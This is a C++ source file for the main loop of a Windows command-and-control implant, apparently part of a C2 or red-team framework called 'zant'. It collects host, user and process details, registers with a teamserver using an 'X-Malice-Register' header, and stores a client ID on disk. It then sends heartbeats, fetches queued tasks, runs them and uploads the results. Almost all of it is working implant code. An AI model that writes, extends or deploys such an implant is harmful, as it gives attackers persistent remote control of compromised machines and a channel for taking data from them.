// Implements the long-lived implant loop around registration, heartbeats, and task polling.

#include "runtime.h"

#include "protocol.h"
#include "tasks.h"
#include "transport.h"

#include <Rpc.h>
#include <windows.h>
#include <lmcons.h>

#include <chrono>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <stdexcept>
#include <string>
#include <thread>

#pragma comment(lib, "rpcrt4.lib")

namespace zant::runtime {

namespace {

// Metadata collected once and reused for every registration attempt.
struct RuntimeMetadata {
    std::string hostname;
    std::string username;
    std::string process_name;
    std::string os;
    std::string arch;
    std::uint32_t pid = 0;
};

// Keeps runtime logging in one place so the loop remains readable.
void log_line(const std::string& message) {
    std::cerr << "[zant] " << message << '\n';
}

// Validates persisted client identifiers before reusing them.
bool is_valid_uuid(const std::string& value) {
    RPC_CSTR uuid_str = reinterpret_cast<RPC_CSTR>(const_cast<char*>(value.c_str()));
    UUID uuid{};
    return UuidFromStringA(uuid_str, &uuid) == RPC_S_OK;
}

// Loads the persisted server-issued client identifier when one is available.
std::string load_clientid(const std::string& path) {
    if (std::ifstream existing(path); existing) {
        std::string value;
        std::getline(existing, value);
        if (is_valid_uuid(value)) {
            return value;
        }
    }

    return {};
}

// Persists the most recently accepted server-issued client identifier.
void save_clientid(const std::string& path, const std::string& clientid) {
    std::filesystem::path file_path(path);
    if (file_path.has_parent_path()) {
        std::filesystem::create_directories(file_path.parent_path());
    }
    std::ofstream output(path, std::ios::trunc);
    output << clientid;
}

// Returns the current executable name for registration metadata.
std::string basename_of_module() {
    char buffer[MAX_PATH] = {0};
    const auto len = GetModuleFileNameA(nullptr, buffer, static_cast<DWORD>(std::size(buffer)));
    if (len == 0 || len >= std::size(buffer)) {
        return "zant.exe";
    }
    return std::filesystem::path(std::string(buffer, len)).filename().string();
}

// Collects the host/process metadata included in registration packets.
RuntimeMetadata collect_metadata() {
    RuntimeMetadata metadata{};

    char hostname[MAX_COMPUTERNAME_LENGTH + 1] = {0};
    DWORD hostname_len = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameA(hostname, &hostname_len)) {
        throw std::runtime_error("GetComputerNameA failed");
    }

    char username[UNLEN + 1] = {0};
    DWORD username_len = UNLEN + 1;
    if (!GetUserNameA(username, &username_len)) {
        throw std::runtime_error("GetUserNameA failed");
    }

    metadata.hostname.assign(hostname, hostname_len);
    metadata.username.assign(username);
    metadata.process_name = basename_of_module();
    metadata.os = "windows";
#if defined(_M_X64)
    metadata.arch = "x64";
#elif defined(_M_IX86)
    metadata.arch = "x86";
#else
    metadata.arch = "unknown";
#endif
    metadata.pid = GetCurrentProcessId();
    return metadata;
}

// Converts runtime metadata into the register payload schema.
RegisterPayload make_register_payload(const RuntimeMetadata& metadata) {
    RegisterPayload payload{};
    payload.implant_type = "coff_loader";
    payload.protocol_version = 1;
    payload.hostname = metadata.hostname;
    payload.username = metadata.username;
    payload.pid = metadata.pid;
    payload.process_name = metadata.process_name;
    payload.os = metadata.os;
    payload.arch = metadata.arch;
    return payload;
}

/**
 * Sends the runtime's registration payload to the teamserver.
 *
 * @param transport HTTP client configured for the teamserver endpoint.
 * @param clientid Previously assigned client identifier, or empty during first registration.
 * @param metadata Host and process metadata collected during startup.
 * @return Server-issued or server-confirmed client identifier.
 */
std::string post_register(const TransportClient& transport, const std::string& clientid, const RuntimeMetadata& metadata) {
    const auto response = transport.post_packet(
        build_register_packet(clientid, make_register_payload(metadata)),
        L"X-Malice-Register: coff-loader-v1\r\n");
    return parse_register_response(response).clientid;
}

/**
 * Sends one heartbeat update describing the runtime's current state.
 *
 * @param transport HTTP client configured for the teamserver endpoint.
 * @param clientid Stable runtime identifier persisted on disk.
 * @param sequence Monotonic heartbeat sequence number.
 * @param status Short runtime status such as `idle`, `busy`, or `error`.
 * @return None.
 */
void post_heartbeat(const TransportClient& transport, const std::string& clientid, std::uint64_t sequence, const std::string& status) {
    HeartbeatPayload payload{};
    payload.sequence = sequence;
    payload.status = status;
    transport.post_packet(build_heartbeat_packet(clientid, payload));
}

/**
 * Polls the teamserver for queued tasks assigned to this runtime.
 *
 * @param transport HTTP client configured for the teamserver endpoint.
 * @param clientid Stable runtime identifier persisted on disk.
 * @return Parsed task envelopes returned by the teamserver.
 */
FetchTaskResponse fetch_tasks(const TransportClient& transport, const std::string& clientid) {
    FetchTaskRequest request{};
    request.want = 1;
    const auto response = transport.post_packet(build_fetch_task_packet(clientid, request));
    return parse_fetch_task_response(response);
}

/**
 * Uploads one completed task result back to the teamserver.
 *
 * @param transport HTTP client configured for the teamserver endpoint.
 * @param clientid Stable runtime identifier persisted on disk.
 * @param task Task envelope that was previously fetched and executed.
 * @param result Execution outcome produced by the task handler.
 * @return None.
 */
void upload_result(const TransportClient& transport, const std::string& clientid, const TaskEnvelope& task, const TaskExecutionResult& result) {
    TaskResultPayload payload{};
    payload.task_id = task.task_id;
    payload.status = result.success ? "success" : "error";
    payload.result_encoding = "utf8";
    payload.result_data = result.result_text;
    transport.post_packet(build_task_result_packet(clientid, payload));
}

}  // namespace

/**
 * Runs the implant until termination or, in `run_once` mode, until one poll cycle completes.
 *
 * @param config Runtime configuration describing transport and timing.
 * @return Process exit code for the implant host.
 */
int run_implant(const Config& config) {
    auto clientid = load_clientid(config.clientid_path);
    const auto metadata = collect_metadata();
    TransportClient transport(config);

    for (;;) {
        try {
            clientid = post_register(transport, clientid, metadata);
            save_clientid(config.clientid_path, clientid);
            log_line("clientid: " + clientid);
            log_line("registration succeeded");
            break;
        } catch (const std::exception& ex) {
            const std::string error = ex.what();
            if (!clientid.empty() && error.find("HTTP status 403") != std::string::npos) {
                log_line("registration rejected for persisted clientid; retrying as a new implant");
                clientid.clear();
                continue;
            }

            log_line(std::string("registration failed: ") + error);
            std::this_thread::sleep_for(std::chrono::seconds(5));
        }
    }

    auto status = std::string("idle");
    std::uint64_t heartbeat_sequence = 0;
    auto last_heartbeat = std::chrono::steady_clock::now() - std::chrono::seconds(config.heartbeat_interval_seconds);
    auto last_poll = std::chrono::steady_clock::now() - std::chrono::seconds(config.poll_interval_seconds);

    for (;;) {
        const auto now = std::chrono::steady_clock::now();

        if (now - last_heartbeat >= std::chrono::seconds(config.heartbeat_interval_seconds)) {
            try {
                post_heartbeat(transport, clientid, heartbeat_sequence++, status);
            } catch (const std::exception& ex) {
                log_line(std::string("heartbeat failed: ") + ex.what());
                status = "error";
            }
            last_heartbeat = now;
        }

        if (status != "busy" && now - last_poll >= std::chrono::seconds(config.poll_interval_seconds)) {
            try {
                const auto fetched = fetch_tasks(transport, clientid);
                last_poll = now;

                for (const auto& task : fetched.tasks) {
                    log_line("received task " + task.task_id + " (" + task.task_type + ")");
                    status = "busy";
                    const auto result = execute_task(task);
                    upload_result(transport, clientid, task, result);
                    log_line("uploaded result for task " + task.task_id);
                    status = result.success ? "idle" : "error";
                }

                if (fetched.tasks.empty()) {
                    status = "idle";
                }

                if (config.run_once) {
                    return 0;
                }
            } catch (const std::exception& ex) {
                log_line(std::string("task poll failed: ") + ex.what());
                status = "error";
                if (config.run_once) {
                    return 1;
                }
            }
        }

        std::this_thread::sleep_for(std::chrono::milliseconds(200));
    }
}

}  // namespace zant::runtime
